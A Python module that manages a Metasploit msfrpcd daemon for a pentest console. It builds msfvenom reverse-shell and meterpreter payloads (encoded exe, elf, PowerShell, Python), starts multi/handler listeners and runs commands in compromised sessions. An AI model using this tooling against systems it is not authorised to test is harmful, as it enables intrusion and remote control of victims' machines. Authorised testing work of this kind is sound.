"""Metasploit (msfrpcd) runtime integration -- trimmed port.

Ported from PentestManusWeb ``system/msf_runtime.py`` (AGPL-3.0-only).
Manages the msfrpcd daemon lifecycle and wraps the MessagePack-RPC API
(auth.login -> job.list / session.list / module execution) plus msfvenom
payload generation.

Dependency policy: ``msgpack`` is optional (``pip install -e ".[msf]"``).
When it is missing every RPC call fails fast with a stable
``msfrpcd-unavailable`` style error and the console shows the msf tab in
degraded mode instead of crashing. msfvenom / msfrpcd binaries are located
via PATH; nothing is installed by this module.
"""

from __future__ import annotations

import base64
import json
import os
import re
import secrets
import shutil
import socket
import ssl
import subprocess
import tempfile
from dataclasses import dataclass, replace
from pathlib import Path
from typing import Any

from app.core import paths
from app.core.config import get_settings

MSF_PAYLOAD_PRESETS = [
    "linux/x64/meterpreter/reverse_tcp",
    "linux/x86/meterpreter/reverse_tcp",
    "windows/x64/meterpreter/reverse_tcp",
    "windows/x86/meterpreter/reverse_tcp",
    "linux/x64/shell_reverse_tcp",
    "windows/x64/shell_reverse_tcp",
    "cmd/unix/reverse_bash",
    "cmd/unix/reverse_python",
]

MSF_FORMATS = ["exe", "elf", "psh", "py"]
MSF_MAX_RESPONSE_BYTES = 32 * 1024 * 1024
_LOOPBACK_HOSTS = {"127.0.0.1", "localhost", "::1"}
# msfvenom takes these as single argv entries: a payload path, never an option
_MSF_PAYLOAD_NAME = re.compile(r"^[a-z0-9]+(?:/[a-z0-9_]+)+$")
_MSF_LHOST = re.compile(r"^[A-Za-z0-9.:\-]+$")


class MsfRpcError(Exception):
    def __init__(self, code: str, message: str):
        super().__init__(message)
        self.code = code
        self.message = message


@dataclass
class MsfConfig:
    host: str = "127.0.0.1"
    port: int = 55553
    username: str = "msf"
    password: str = ""
    ssl: bool = True


@dataclass
class MsfStatus:
    daemon_running: bool = False
    connected: bool = False
    configured: bool = False
    available: bool = True  # False when msgpack dependency is missing
    version: str = ""
    reason: str = ""
    persisted: bool = True  # False when the config could only be kept in memory


# The RPC password lives in one file under the data directory, mode 0600.
# Before that directory existed it was written next to the code, which a
# container rebuild or an upgrade silently dropped.
_LEGACY_CONFIG_PATH = Path(__file__).resolve().parents[1] / "msf_runtime" / "config" / "msf_rpc.json"
_memory_cfg: MsfConfig | None = None  # only while the file cannot be written

_daemon_proc: subprocess.Popen | None = None
_daemon_log: Any = None  # temp file with msfrpcd's stderr
_daemon_exit_reported = False
_daemon_auth_pending = False  # a daemon we started has not been checked for enforcing its password


def _config_path() -> Path:
    return paths.msf_config_path()


def _cfg_from_dict(data: dict[str, Any]) -> MsfConfig:
    cfg = MsfConfig()
    try:
        port = int(data.get("port", cfg.port))
    except (TypeError, ValueError):
        port = cfg.port
    cfg.host = str(data.get("host") or cfg.host).strip()[:255]
    cfg.port = max(1, min(65535, port))
    cfg.username = str(data.get("username") or cfg.username).strip()[:64]
    cfg.password = str(data.get("password") or "")
    cfg.ssl = bool(data.get("ssl", True))
    return cfg


def _read_config_file() -> MsfConfig | None:
    for path in (_config_path(), _LEGACY_CONFIG_PATH):
        try:
            if not path.is_file():
                continue
            data = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            continue
        if isinstance(data, dict):
            cfg = _cfg_from_dict(data)
            if path == _config_path():
                _restrict_mode(path)
            return cfg
    return None


def _restrict_mode(path: Path) -> None:
    """The file holds the RPC password: owner read/write, nothing else."""
    try:
        if path.stat().st_mode & 0o077:
            path.chmod(0o600)
    except OSError:
        pass


def _write_config(cfg: MsfConfig) -> None:
    """Atomic write, created with mode 0600 (never briefly world-readable)."""
    path = _config_path()
    path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    payload = json.dumps(
        {
            "host": cfg.host,
            "port": cfg.port,
            "username": cfg.username,
            "password": cfg.password,
            "ssl": cfg.ssl,
        },
        indent=2,
    )
    fd, tmp_name = tempfile.mkstemp(prefix=".msf_rpc-", dir=str(path.parent))
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(payload)
        os.replace(tmp_name, path)
    except OSError:
        try:
            os.unlink(tmp_name)
        except OSError:
            pass
        raise
    _restrict_mode(path)


def _persist(cfg: MsfConfig) -> bool:
    global _memory_cfg
    try:
        _write_config(cfg)
    except OSError:
        _memory_cfg = cfg
        return False
    _memory_cfg = None
    return True


def _load_config() -> MsfConfig:
    """The stored settings; a missing or unreadable file yields a fresh
    password, which stays stable in memory until it can be written."""
    global _memory_cfg
    stored = _read_config_file()
    if stored is not None:
        if stored.password:
            return stored
        stored.password = secrets.token_urlsafe(24)
        return stored
    if _memory_cfg is not None:
        return replace(_memory_cfg)
    cfg = MsfConfig(password=secrets.token_urlsafe(24))
    _memory_cfg = cfg
    return replace(cfg)


def _save_config(cfg: MsfConfig) -> None:
    _persist(cfg)


def get_config(masked: bool = True) -> dict[str, Any]:
    cfg = _load_config()
    return {
        "host": cfg.host,
        "port": cfg.port,
        "username": cfg.username,
        "password": "********" if masked else cfg.password,
        "ssl": cfg.ssl,
        "persisted": _read_config_file() is not None,
    }


def update_config(
    *, host: str, port: int, username: str, password: str, ssl: bool
) -> dict[str, Any]:
    host = (host or "").strip()
    username = (username or "").strip()
    if not host or len(host) > 255 or any(ch.isspace() for ch in host):
        raise MsfRpcError("bad-config", "msfrpcd 主机名不能为空或含空白字符")
    if not 1 <= int(port) <= 65535:
        raise MsfRpcError("bad-config", "端口须在 1–65535 之间")
    if not username or len(username) > 64:
        raise MsfRpcError("bad-config", "用户名长度须为 1–64 个字符")
    cfg = _load_config()
    cfg.host = host
    cfg.port = int(port)
    cfg.username = username
    if password:
        cfg.password = password
    cfg.ssl = bool(ssl)
    persisted = _persist(cfg)
    result = get_config(masked=True)
    result["persisted"] = persisted
    return result


def _msgpack_available() -> bool:
    try:
        import msgpack  # noqa: F401

        return True
    except ImportError:
        return False


def _msfrpcd_path() -> str | None:
    return shutil.which("msfrpcd")


def _msfvenom_path() -> str | None:
    return shutil.which("msfvenom")


def _daemon_log_tail() -> str:
    if _daemon_log is None:
        return ""
    try:
        _daemon_log.seek(0)
        text = _daemon_log.read(65536)
    except (OSError, ValueError):
        return ""
    if isinstance(text, bytes):
        text = text.decode("utf-8", errors="replace")
    return text.strip()[-300:]


def _daemon_exit_reason() -> str:
    tail = _daemon_log_tail()
    if "password must be specified" in tail:
        # an msfrpcd too old to read the password from the environment
        return (
            "当前 msfrpcd 不支持从环境变量读取口令，已拒绝启动（口令不会出现在进程列表中）；"
            "请升级 metasploit-framework 后重试"
        )
    return f"msfrpcd 已退出：{tail}" if tail else "msfrpcd 已退出"


def _check_daemon_auth(cfg: MsfConfig) -> None:
    """A daemon we started must reject a wrong password. One that accepts
    any password is stopped: it would hand the framework to the network."""
    global _daemon_auth_pending
    _daemon_auth_pending = False
    try:
        wrong = MsfRpcClient(
            cfg.host, cfg.port, cfg.username, "wrong-" + secrets.token_hex(8), cfg.ssl
        )
    except MsfRpcError:
        return
    wrong.close()
    stop_daemon()
    raise MsfRpcError(
        "rpc-unauthenticated", "msfrpcd 接受了错误的口令（未启用认证），已将其停止"
    )


def daemon_status() -> MsfStatus:
    global _daemon_exit_reported
    status = MsfStatus(configured=_config_path().is_file(), persisted=_read_config_file() is not None)
    if not _msgpack_available():
        status.available = False
        status.reason = "msgpack 未安装（pip install -e '.[msf]'）；MSF 集成处于降级模式"
        return status
    if not _msfrpcd_path():
        status.reason = "未找到 msfrpcd（请安装 metasploit-framework）"
        return status
    if _daemon_proc is not None and _daemon_proc.poll() is None:
        status.daemon_running = True
    elif _daemon_proc is not None and not _daemon_exit_reported:
        _daemon_exit_reported = True
        status.reason = _daemon_exit_reason()
        return status
    cfg = _load_config()
    try:
        with MsfRpcClient.from_config(cfg) as rpc:
            version = rpc.core_version()
        if _daemon_auth_pending:
            _check_daemon_auth(cfg)
        status.connected = True
        status.version = version
    except MsfRpcError as exc:
        if exc.code == "rpc-unauthenticated":
            status.daemon_running = False  # it has just been stopped
            status.reason = exc.message
        else:
            status.reason = "RPC 未连接（守护进程未运行或凭据不匹配）"
    return status


def start_daemon() -> MsfStatus:
    """Start msfrpcd with this instance's credentials.

    The password reaches the daemon through its environment, never through
    argv where every local user can read it."""
    global _daemon_proc, _daemon_log, _daemon_exit_reported, _daemon_auth_pending
    path = _msfrpcd_path()
    if not path:
        raise MsfRpcError("msfrpcd-missing", "未找到 msfrpcd 可执行文件")
    if not _msgpack_available():
        raise MsfRpcError("dependency-missing", "msgpack 未安装；先执行 pip install -e '.[msf]'")
    cfg = _load_config()
    if not _config_path().is_file():
        _persist(cfg)  # the password must outlive this process
    if _daemon_proc and _daemon_proc.poll() is None:
        return daemon_status()
    _daemon_log = tempfile.TemporaryFile(prefix="agentcapture-msfrpcd-")
    _daemon_proc = subprocess.Popen(
        [
            path,
            "-a",
            cfg.host,
            "-p",
            str(cfg.port),
            *(["-S"] if not cfg.ssl else []),  # -S DISABLES SSL in msfrpcd
        ],
        stdout=subprocess.DEVNULL,
        stderr=_daemon_log,
        env={**os.environ, "MSF_RPC_USER": cfg.username, "MSF_RPC_PASS": cfg.password},
    )
    _daemon_exit_reported = False
    _daemon_auth_pending = True
    return daemon_status()


def stop_daemon() -> MsfStatus:
    global _daemon_proc, _daemon_log, _daemon_auth_pending
    if _daemon_proc and _daemon_proc.poll() is None:
        _daemon_proc.terminate()
        try:
            _daemon_proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            _daemon_proc.kill()
    _daemon_proc = None
    _daemon_auth_pending = False
    if _daemon_log is not None:
        try:
            _daemon_log.close()
        except OSError:
            pass
        _daemon_log = None
    return daemon_status()


def _tls_context(host: str, *, cafile: str | None = None) -> ssl.SSLContext:
    """Verified against the system trust store (or ``cafile``) for a remote
    daemon. A daemon on this host presents a self-signed certificate it
    generates itself, so there is nothing to verify it against; there the
    RPC password is what establishes identity."""
    context = ssl.create_default_context(cafile=cafile or None)
    if host.strip("[]").lower() in _LOOPBACK_HOSTS:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    return context


class MsfRpcClient:
    """Minimal MessagePack-RPC client for msfrpcd (lazy msgpack import).

    Usable as a context manager; :meth:`close` releases the socket.
    A remote daemon's certificate is verified (``MSF_RPC_CAFILE`` for a
    private CA), a loopback daemon's is not."""

    def __init__(
        self,
        host: str,
        port: int,
        username: str,
        password: str,
        ssl: bool,
        *,
        cafile: str | None = None,
    ):
        if not _msgpack_available():
            raise MsfRpcError("dependency-missing", "msgpack 未安装")
        self._msgpack = __import__("msgpack")
        self._token: str | None = None
        sock = None
        try:
            sock = socket.create_connection((host, port), timeout=8)
            if ssl:
                verify = host.strip("[]").lower() not in _LOOPBACK_HOSTS
                context = _tls_context(host, cafile=cafile)
                sock = context.wrap_socket(sock, server_hostname=host if verify else None)
            self._sock = sock
            self._counter = 0
            self._login(username, password)
        except OSError as exc:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
            raise MsfRpcError("connection-failed", f"msfrpcd 连接失败: {exc}") from exc
        except MsfRpcError:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
            raise

    @classmethod
    def from_config(cls, cfg: MsfConfig | None = None) -> MsfRpcClient:
        cfg = cfg or _load_config()
        return cls(
            cfg.host,
            cfg.port,
            cfg.username,
            cfg.password,
            cfg.ssl,
            cafile=(get_settings().msf_rpc_cafile or "").strip() or None,
        )

    def __enter__(self) -> MsfRpcClient:
        return self

    def __exit__(self, *exc_info) -> None:
        self.close()

    def close(self) -> None:
        sock = getattr(self, "_sock", None)
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
            self._sock = None

    def _call(self, method: str, *args: Any) -> Any:
        self._counter += 1
        if getattr(self, "_sock", None) is None:
            raise MsfRpcError("connection-closed", "msfrpcd 连接已关闭")
        # job and session ids come back as integer map keys
        unpacker = self._msgpack.Unpacker(raw=False, strict_map_key=False)
        try:
            self._sock.sendall(self._msgpack.packb([method, list(args)]))
            received = 0
            while True:
                chunk = self._sock.recv(65536)
                if not chunk:
                    raise MsfRpcError("connection-closed", "msfrpcd 连接中断")
                received += len(chunk)
                if received > MSF_MAX_RESPONSE_BYTES:
                    raise MsfRpcError("response-too-large", "msfrpcd 响应超过大小上限")
                unpacker.feed(chunk)
                for result in unpacker:
                    return self._check(result)
        except OSError as exc:
            self.close()
            raise MsfRpcError("connection-failed", f"msfrpcd 连接失败: {exc}") from exc

    @staticmethod
    def _check(result: Any) -> Any:
        if isinstance(result, dict) and result.get("error"):
            raise MsfRpcError("rpc-error", str(result.get("error_message") or result.get("error")))
        if isinstance(result, dict) and result.get("result") == "failure":
            raise MsfRpcError(
                "rpc-failure",
                str(result.get("error_message") or result.get("error_code") or "failure"),
            )
        return result.get("response") if isinstance(result, dict) and "response" in result else result

    def _login(self, username: str, password: str) -> None:
        result = self._call("auth.login", username, password)
        self._token = result.get("token") if isinstance(result, dict) else None
        if not self._token:
            raise MsfRpcError("auth-failed", "msfrpcd 认证失败")

    def core_version(self) -> str:
        result = self._call("core.version", self._token)
        version = (
            ".".join(str(part) for part in result.values()) if isinstance(result, dict) else ""
        )
        return version

    def list_listeners(self) -> list[dict[str, Any]]:
        jobs = self._call("job.list", self._token) or {}
        listeners = []
        for job_id, info in (jobs or {}).items():
            item = info if isinstance(info, dict) else {}
            listeners.append(
                {
                    "jobId": int(job_id),
                    "name": item.get("name") or "",
                    "payload": (item.get("datastore") or {}).get("PayloadName", ""),
                    "lhost": (item.get("datastore") or {}).get("LHOST", ""),
                    "lport": (item.get("datastore") or {}).get("LPORT", ""),
                }
            )
        return listeners

    def stop_listener(self, job_id: int) -> None:
        self._call("job.stop", self._token, job_id)

    def create_listener(self, *, payload: str, lhost: str, lport: int) -> int:
        datastore = {"LHOST": lhost, "LPORT": lport, "ExitOnSession": False}
        result = self._call("module.execute", self._token, "exploit", "multi/handler", datastore)
        job_id = result.get("job_id") if isinstance(result, dict) else None
        if job_id is None:
            raise MsfRpcError("listener-failed", "创建监听 handler 失败")
        return int(job_id)

    def list_sessions(self) -> list[dict[str, Any]]:
        raw = self._call("session.list", self._token) or {}
        sessions = []
        for sid, info in (raw or {}).items():
            sessions.append(
                {
                    "id": str(sid),
                    "type": info.get("type") or "",
                    "info": info.get("desc") or info.get("info") or "",
                    "tunnelLocal": info.get("tunnel_local") or "",
                    "tunnelPeer": info.get("tunnel_peer") or "",
                    "username": info.get("username") or "",
                    "hostname": info.get("host") or "",
                    "arch": info.get("arch") or "",
                    "platform": info.get("platform") or "",
                }
            )
        return sessions

    @staticmethod
    def _session_number(session_id: str) -> int:
        try:
            return int(str(session_id).strip())
        except (TypeError, ValueError) as exc:
            raise MsfRpcError("bad-session", f"无效的会话 ID：{session_id!r}") from exc

    def run_session_command(self, session_id: str, command: str) -> str:
        result = self._call("session.shell_write", self._token, self._session_number(session_id), command + "\n")
        if not isinstance(result, dict) or "write_count" not in result:
            raise MsfRpcError("shell-write-failed", "写入命令失败")
        import time

        time.sleep(0.8)
        read = self._call("session.shell_read", self._token, int(session_id))
        return (read or {}).get("data", "") if isinstance(read, dict) else ""

    def close_session(self, session_id: str) -> None:
        self._call("session.kill", self._token, self._session_number(session_id))


def generate_payload(*, payload: str, lhost: str, lport: int, fmt: str) -> dict[str, Any]:
    """Wrap msfvenom to produce a raw payload artifact."""
    msfvenom = _msfvenom_path()
    if not msfvenom:
        raise MsfRpcError("msfvenom-missing", "未找到 msfvenom 可执行文件")
    if fmt not in MSF_FORMATS:
        raise MsfRpcError("bad-format", f"不支持的格式 {fmt}；可选：{', '.join(MSF_FORMATS)}")
    if not _MSF_PAYLOAD_NAME.match(payload or ""):
        raise MsfRpcError("bad-payload", "payload 须形如 windows/x64/meterpreter/reverse_tcp")
    if not _MSF_LHOST.match(lhost or ""):
        raise MsfRpcError("bad-lhost", "LHOST 只能包含字母、数字、点、冒号与连字符")
    fmt_args = {
        "exe": ["-f", "exe", "-e", "x86/shikata_ga_nai"],
        "elf": ["-f", "elf"],
        "psh": ["-f", "psh"],
        "py": ["-f", "python"],
    }[fmt]
    suffix = {"exe": "exe", "elf": "elf", "psh": "ps1", "py": "py"}[fmt]
    proc = subprocess.run(
        [msfvenom, "-p", payload, f"LHOST={lhost}", f"LPORT={lport}", *fmt_args, "-o", "-"],
        capture_output=True,
        timeout=120,
    )
    if proc.returncode != 0:
        raise MsfRpcError("msfvenom-failed", proc.stderr.decode("utf-8", "replace")[:500])
    return {
        "filename": f"payload_{payload.split('/')[-1]}_{lport}.{suffix}",
        "contentBase64": base64.b64encode(proc.stdout).decode("ascii"),
        "size": len(proc.stdout),
    }
